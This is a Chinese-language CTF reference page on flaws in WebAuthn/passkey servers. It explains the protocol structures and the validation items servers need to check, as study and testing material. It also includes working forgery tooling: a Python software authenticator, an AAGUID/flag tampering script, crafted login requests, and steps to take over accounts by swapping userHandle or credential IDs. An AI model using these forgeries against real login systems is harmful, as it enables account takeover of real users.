---
title: CTF Web - WebAuthn / Passkey 注册与断言校验缺陷
categories: ["web"]
topics:
  - WebAuthn 注册与断言
  - CBOR 与 COSE 公钥
  - authenticatorData 位域
  - attestation 与 AAGUID
  - RP ID / origin 绑定
  - passkey 同步与 BE/BS
signals:
  - "navigator.credentials.create"
  - "navigator.credentials.get"
  - "clientDataJSON"
  - "authenticatorData"
  - "webauthn.create"
  - "AAGUID"
load_when: 题目出现 passkey 登录、WebAuthn 注册/断言接口，或需要伪造 clientDataJSON/authenticatorData 绕过校验时加载。
---
# WebAuthn / Passkey 注册与断言校验缺陷

> **适用版本**: WebAuthn Level 1–3；CTAP 2.0/2.1；Chrome 108+；python-fido2 1.x；cbor2 5.x
> **最后更新**: 2026-12-03
> **覆盖**: 注册/断言结构、CBOR/COSE 解码、服务端校验项、attestation 缺失、RP ID/origin、passkey 同步语义、CTF 伪造与重放
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 前端调用 `navigator.credentials.create()`（注册）或 `.get()`（登录），参数里有 `challenge`、`rp.id`、`user.id`、`pubKeyCredParams`。
- 接口形如 `/register/begin`、`/register/finish`、`/login/begin`、`/login/finish`、`/webauthn/*`。
- 报文出现 `clientDataJSON`、`authenticatorData`、`attestationObject`、`signature`、`userHandle`（base64url）。
- 出现 `webauthn.create` / `webauthn.get` 字面量、`fmt`/`attStmt`/`AAGUID`，或登录按钮标「使用密钥登录」。

### 5 分钟检查清单

```bash
# 1) 取注册 options：看 rp.id、user.id、challenge 长度、excludeCredentials
curl -s -c jar -X POST https://target/register/begin -H 'Content-Type: application/json' \
  -d '{"username":"alice"}' | tee begin.json

# 2) 再取一次，比较 challenge 是否相同（相同=可重放）
curl -s -b jar -X POST https://target/register/begin -H 'Content-Type: application/json' -d '{"username":"alice"}'

# 3) 解码 clientDataJSON 与 authenticatorData 头 37 字节
python3 -c "import base64,json,sys;d=sys.argv[1];print(json.loads(base64.urlsafe_b64decode(d+'='*(-len(d)%4))))" '<b64url>'
python3 -c "import base64,sys;d=base64.urlsafe_b64decode(sys.argv[1]+'==');print(d[:32].hex(),hex(d[32]),int.from_bytes(d[33:37],'big'))" '<authData>'

# 4) 期望的 rpIdHash
python3 -c "import hashlib;print(hashlib.sha256(b'target.example').hexdigest())"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 两次 begin 的 `challenge` 相同 | challenge 未按 ceremony 生成，断言可重放 |
| finish 只回 `{"ok":true}` 且无 Cookie 变化 | 身份由 `userHandle`/`credId` 定位，测账号绑定 |
| 改 `origin` 仍通过 | 注册环节漏检；断言环节则说明签名都没验 |
| `fmt:"none"` | 注册响应无签名，`origin`/`type`/`AAGUID`/`credId` 全可编辑 |
| 登录 `allowCredentials` 为空 | 走 discoverable credential，`userHandle` 是账号键 |
| 报错文案含 `webauthn4j`/`fido2`/`go-webauthn` | 库校验较全，缺陷多在 challenge 存储、origin 白名单、用户映射 |

## 核心知识点

### 1. 报文结构

注册 options：`{challenge, rp:{id,name}, user:{id,name,displayName}, pubKeyCredParams:[{type:"public-key",alg:-7}], attestation:"none", authenticatorSelection, excludeCredentials}`。

注册 finish：`{id, rawId, type:"public-key", response:{clientDataJSON, attestationObject, transports}}`。断言 finish：`{id, rawId, response:{clientDataJSON, authenticatorData, signature, userHandle}}`——断言**没有** `attestationObject`，`authenticatorData` 也通常不含凭据公钥。`clientDataJSON` 是 JSON：`{type, challenge, origin, crossOrigin, topOrigin?}`。

### 2. authenticatorData 布局与 flags

| 偏移 | 长度 | 内容 |
| --- | --- | --- |
| 0 | 32 | `rpIdHash = SHA-256(rpId)` |
| 32 | 1 | flags |
| 33 | 4 | signCount（大端） |
| 37 | 16 | AAGUID（仅注册，AT=1） |
| 53 | 2 | credentialIdLength |
| 55 | n | credentialId |
| 55+n | 变长 | COSE 公钥（CBOR，仅注册） |

flags：`0x01` UP 在场、`0x04` UV 已验证、`0x08` BE 可备份、`0x10` BS 已同步、`0x40` AT、`0x80` ED 扩展。注册典型 `0x45`，断言典型 `0x05`。COSE：`{1:2,3:-7,-1:1,-2:x,-3:y}`（ES256）；alg `-7` ES256、`-8` EdDSA、`-257` RS256、`-37` PS256。

### 3. 服务端校验判定表

| # | 规范要求 | CTF 缺口 |
| --- | --- | --- |
| 1 | `type` 为 create/get | 不校验 → 注册响应当登录用 |
| 2 | `challenge` 等于本会话值且一次性 | 固定/不绑会话 → 重放、跨用户 |
| 3 | `origin` 精确白名单 | 前缀/后缀匹配 → `target.evil.com` |
| 4 | `rpIdHash == SHA-256(rpId)` | 不校验 → 任意域凭据可用 |
| 5 | UP 置位；要求 UV 时必须置位 | 不查 UV → 无生物识别也过 |
| 6 | signCount 递增（或同为 0） | 不查 → 克隆/重放 |
| 7 | 用存储公钥验签，覆盖 `authData‖SHA256(clientDataJSON)` | 用请求自带公钥 → 自签通过 |
| 8 | credId 归属该账号 | 按 `userHandle` 定位 → 换 handle 越权 |
| 9 | alg 属于 `pubKeyCredParams` 且与公钥一致 | 接受任意 alg |
| 10 | 服务端排重 credId | 仅 `excludeCredentials`（客户端）→ 一凭据挂两账号 |

### 4. attestation 与「none 的代价」

`none` 无签名（passkey 默认）；`self` 用凭据私钥自签；`packed`/`fido-u2f`/`tpm`/`android-key` 带 `x5c` 可验厂商链。`fmt:"none"` 时 `origin`、`type`、`AAGUID`、`credId`、`signCount` 均无签名保护，只能靠服务端自查——这与断言不同：断言签名覆盖 `authenticatorData` 与 `clientDataJSON` 哈希，改一字节即失效。

### 5. RP ID、origin 与相关源站

`rpId` 是 host 或其可注册后缀（`login.target.example` 可用 `target.example`，反向不行），不含 scheme/port。浏览器出证前自查 `rpIdHash`/`origin`，故漏洞只在服务端复验。跨源 iframe 调用时 `crossOrigin=true` 并附 `topOrigin`；`https://<rp-id>/.well-known/webauthn` 的 `{"origins":[...]}` 允许多域共用 RP ID，CTF 里常写成通配。

### 6. passkey 同步与 signCount 语义

同步 passkey 私钥在厂商云复制，故 `BE=1`，已同步副本 `BS=1`；其 `signCount` 常恒 0（副本独立计数无意义）。所以「计数不增即克隆」会误杀真实用户；设备绑定凭据（`BE=0`）计数回退才是信号，且并发乱序也会回退，只能记日志不能当证明。

## 攻击链与解题流程

### Step 1：判定实现栈与校验位置

看字段命名：标准 `publicKey` 包装多为 JS/Node；`credentialCreationOptions` 常是 Spring + webauthn4j；`attestationObject` 以 hex 传输多为 Go。字段风格决定默认强度，报错文案可盲测卡在哪一步。若无 begin/finish 而是「一次验完」，直接从历史包抄完整响应重放。

### Step 2：造一份能登录的基线凭据

用 Chromium DevTools 的 WebAuthn 面板建虚拟认证器（`ctap2` + resident key + user verification），或用下节脚本自签。基线必须成功登录，否则先修环境（HTTPS、`localhost` 豁免、时钟），不要急着改字段。

### Step 3：逐项篡改定位缺失校验

每步只改一项，观察返回：

```http
POST /login/finish HTTP/1.1
Host: target.example
Content-Type: application/json

{"id":"<credId>","rawId":"<credId>","type":"public-key",
 "response":{"clientDataJSON":"<改过 origin>","authenticatorData":"<原样>",
             "signature":"<原样>","userHandle":"<改过>"}}
```

再改 `signature` 一字节：若仍 200 即未验签；若 401 则是验签但漏查 origin（该区分需实测，不同库错误处理不同）。失败分支：`challenge mismatch` 说明绑定有效，转测一次性（同 challenge 提两次）；`Invalid signature` 说明验签正常，转打账号映射。

### Step 4：账号映射越权

1. 只按 `userHandle` 找账号：把自己的 handle 改成 `admin`（常等于用户名/邮箱）。
2. 按 `credId` 取公钥却按请求 `username` 取账号：自己 credId + 自己签名 + `username=admin`。
3. finish 回传 `user` 对象并 upsert：改 `user.id` 覆盖他人记录。

### Step 5：注册侧绕过（none 红利）

`fmt:"none"` 下可改 `origin`、`type`、`AAGUID`（绕过厂商白名单）、`credId`（碰撞已存在凭据）、`signCount`（极大值）：

```bash
python3 - <<'EOF'
import cbor2, base64
att = cbor2.loads(base64.urlsafe_b64decode(open('att.b64').read().strip()+'=='))
ad = bytearray(att['authData']); ad[32] = 0x45
ad[37:53] = bytes.fromhex('00112233445566778899aabbccddeeff')   # 伪造 AAGUID
att['authData'] = bytes(ad)
print(base64.urlsafe_b64encode(cbor2.dumps(att)).decode().rstrip('='))
EOF
```

## 常见变体与绕过

- **challenge 固定/全局**：存成模块级变量或不绑定会话；验证方式为同 challenge 提交两次。
- **origin 弱比较**：`startsWith("https://target")`（`target.evil.com` 过）、`endsWith`（`eviltarget` 过）、`includes`。注意 origin 无路径，比较对象带路径即取错字段。
- **rpIdHash 现算**：服务端用请求里的 rpId 现算自比，等于未校验；用全 0 的 32 字节试探。
- **alg 宽松**：只下发 `-7` 却不校验 COSE alg，或接受 `none`。
- **签名格式**：DER 换成 raw `r‖s`、截断、空串，看是否 500（崩溃也是信息）。
- **UV 不查**：`flags=0x01` 在要求生物识别处直接通过。
- **排重只在客户端**：直接发 finish 把同一 credId 挂到第二账号，再登录受害者。
- **BE/BS 篡改**：注册未签名时把设备绑定凭据改成「已同步」，绕过仅允许硬件密钥的策略。

## 工具与脚本模板

### 软件认证器（注册 + 断言）

```python
import os, json, base64, hashlib, cbor2
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import hashes

b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
key = ec.generate_private_key(ec.SECP256R1()); n = key.public_key().public_numbers()
cose = {1: 2, 3: -7, -1: 1, -2: n.x.to_bytes(32, 'big'), -3: n.y.to_bytes(32, 'big')}

def auth_data(rp_id, flags, cnt=0, cred=None, pub=None):
    out = hashlib.sha256(rp_id.encode()).digest() + bytes([flags]) + cnt.to_bytes(4, 'big')
    return out + (b'\x00'*16 + len(cred).to_bytes(2,'big') + cred + cbor2.dumps(pub) if flags & 0x40 else b'')

rp, origin, cred = "target.example", "https://target.example", os.urandom(16)
chal = b64u(os.urandom(32))
cd1 = json.dumps({"type":"webauthn.create","challenge":chal,"origin":origin}).encode()
att = {"fmt":"none","attStmt":{},"authData":auth_data(rp, 0x45, 0, cred, cose)}
reg = {"id":b64u(cred),"rawId":b64u(cred),"type":"public-key",
       "response":{"clientDataJSON":b64u(cd1),"attestationObject":b64u(cbor2.dumps(att))}}

ad = auth_data(rp, 0x05, 1)
cd2 = json.dumps({"type":"webauthn.get","challenge":chal,"origin":origin}).encode()
sig = key.sign(ad + hashlib.sha256(cd2).digest(), ec.ECDSA(hashes.SHA256()))   # DER
asr = {"id":b64u(cred),"rawId":b64u(cred),"type":"public-key",
       "response":{"clientDataJSON":b64u(cd2),"authenticatorData":b64u(ad),
                   "signature":b64u(sig),"userHandle":b64u(b'alice')}}
print(json.dumps(reg)); print(json.dumps(asr))
```

浏览器输出的 `signature` 是 DER，部分服务端库收 raw `r‖s`；给错会报 `signature invalid`——**需实测**目标库偏好。

### 解码与复核

```bash
pip install cbor2 cryptography fido2
python3 -c "import cbor2,base64,sys;print(cbor2.loads(base64.urlsafe_b64decode(sys.argv[1]+'==')))" '<attestationObject>'
python3 -c "
from fido2.webauthn import AuthenticatorData
from fido2.utils import websafe_decode
import sys; ad = AuthenticatorData(websafe_decode(sys.argv[1]))
print(ad.flags, ad.counter, ad.rp_id_hash.hex())" '<authData>'
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 改 origin 通过就说不校验 origin | 再改 signature 一字节区分「未验签」与「验签漏查 origin」 |
| 以为浏览器端可伪造 | 浏览器自校验 rpIdHash/origin/type，攻击面只在服务端与软件认证器 |
| 把 none 当成无保护 | 仍保护 challenge 与 RP 绑定，只是注册响应无签名 |
| 用同步 passkey 测计数 | 计数恒 0，应改用 `BE=0` 凭据测回退 |
| 只改 `id` 不改 `rawId` | 两字段常被分别使用，需分别测 |
| challenge 按 username 存 | A 的 challenge + B 的凭据提交，验证跨会话 |
| 500 当成坏消息 | 栈/库名常泄露，可据此换攻击面 |

## 进阶方向

- 跨源 iframe + `publickey-credentials-get` 权限策略，与点击劫持组合成无交互签名（见 `knowledge/web-clickjacking-postmessage.md`）。
- Conditional UI 探测：`allowCredentials:[]` 可判断浏览器是否存有该站 passkey。
- CTAP2 扩展 `hmac-secret`/`largeBlob`，以及 `credProtect` 语义。
- 与 OIDC 组合时 `amr/acr` 若被信任而 UV 实际未校验，可降级认证等级——见 `knowledge/web-oauth-oidc.md`。

## 参考来源

- [W3C: Web Authentication Level 3](https://www.w3.org/TR/webauthn-3/) — 访问于 2026-12-03
- [FIDO Alliance: CTAP 2.1](https://fidoalliance.org/specs/fido-v2.1-ps-20210615/fido-client-to-authenticator-protocol-v2.1-ps-20210615.html) — 访问于 2026-12-03
- [RFC 8949: CBOR](https://www.rfc-editor.org/rfc/rfc8949) — 访问于 2026-12-03
- [MDN: Web Authentication API](https://developer.mozilla.org/en-US/docs/Web/API/Web_Authentication_API) — 访问于 2026-12-03
- [OWASP WSTG 8.12: Passkeys and WebAuthn](https://wstg.owasp.org/latest/08-Authentication/12-Passkeys_and_WebAuthn/) — 访问于 2026-12-03
- [OWASP Cheat Sheet: Passkey Security](https://cheatsheetseries.owasp.org/cheatsheets/Passkey_Security_Cheat_Sheet.html) — 访问于 2026-12-03
- [passkeys.dev: Related Origin Requests](https://passkeys.dev/docs/advanced/related-origins/) — 访问于 2026-12-03
- [duo-labs/webauthn](https://github.com/duo-labs/webauthn) — 访问于 2026-12-03
- [arnavps/CTF-Web-Exploitation: webauthn1-2](https://github.com/arnavps/CTF-Web-Exploitation/blob/main/webauthn1-2/README.md) — 访问于 2026-12-03
